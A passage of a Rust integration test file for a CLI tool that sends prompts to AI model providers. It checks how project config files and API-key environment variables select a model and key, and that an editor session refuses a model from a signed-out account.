                "account = \"anthropic@work\"\nbase_url = \"{address}\"\napi_key_env = \"ANTHROPIC_API_KEY\"\n\
                 [providers.\"anthropic@work\"]\nplain_http = \"x\"\n[models]\n\"anthropic@work\" = \"m\"\n"
            ),
            "",
        ),
    ] {
        home.project_file(&file);
        home.works(&["projects", "approve", "--yes"]);
        let before = home.mark();
        let output = home
            .command(&["ask", "Hello."])
            .env("DEEPSEEK_API_KEY", "exported-fixture-key")
            .env("ANTHROPIC_API_KEY", "exported-fixture-key")
            .output()
            .expect("rune");
        let shown = text(&output);
        assert!(output.status.success(), "{file}: {shown}");
        assert!(shown.contains(line), "{file}: {shown}");
        let asked = answers(&home.server);
        assert_eq!(asked.len(), before + 1, "{file}: {shown}");
        let last = asked.last().expect("a request");
        assert_eq!(last.json()["model"], SONNET, "{file}");
        if line.is_empty() {
            assert_eq!(key_of(last), WORK, "{file}: {shown}");
        }
    }
    assert!(trap.asked().is_empty(), "{:?}", trap.lines());
}

/// An editor sets the model it remembers on each new thread, also when the account it
/// was served by is signed out.
#[test]
fn a_model_of_an_account_that_is_gone_is_refused_in_an_editor() {
    let home = Home::connected();
    home.works(&["auth", "logout", "anthropic@work"]);
    let before = home.mark();
    let mut editor = Editor::over(home.command(&["acp"]));
    let session = editor.open(&home.project());
    let choice = format!("anthropic@work::{SONNET}");
    let refused = editor.answer_to(
        7,
        "session/set_config_option",
        &json!({"sessionId": session, "configId": "model", "value": choice}),
    );
    let said = refused["error"]["message"].as_str().unwrap_or_default();
    assert!(
        said.contains("anthropic@work is not connected"),
        "{refused}"
    );
    // The session is where it was.
    editor.prompt(8, &session);
    drop(editor);
    let asked = home.server.asked();
    assert!(asked.len() > before);
    assert!(
        asked[before..]
            .iter()
            .all(|asked| !asked.body.contains("::"))
    );
}
